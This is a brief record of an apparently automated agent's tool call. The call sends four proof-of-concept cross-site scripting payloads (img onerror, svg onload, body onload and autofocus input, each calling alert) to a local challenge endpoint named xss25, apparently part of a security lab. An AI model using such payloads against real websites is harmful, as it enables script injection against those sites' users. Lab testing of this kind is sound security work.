# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"concurrent":1,"form":{"solution":"{{params(payload)}}"},"fuzztag":true,"max-requests":4,"method":"POST","regexp-match":"solution-text|XSS","url":"http://127.0.0.1:32771/xss25","variables":{"payload":["\u003cimg src=x onerror=alert('XSS')\u003e","\u003csvg onload=alert('XSS')\u003e","\u003cbody onload=alert('XSS')\u003e","\u003cinput onfocus=alert('XSS') autofocus\u003e"]}},"identifier":"test_event_payloads"}
```

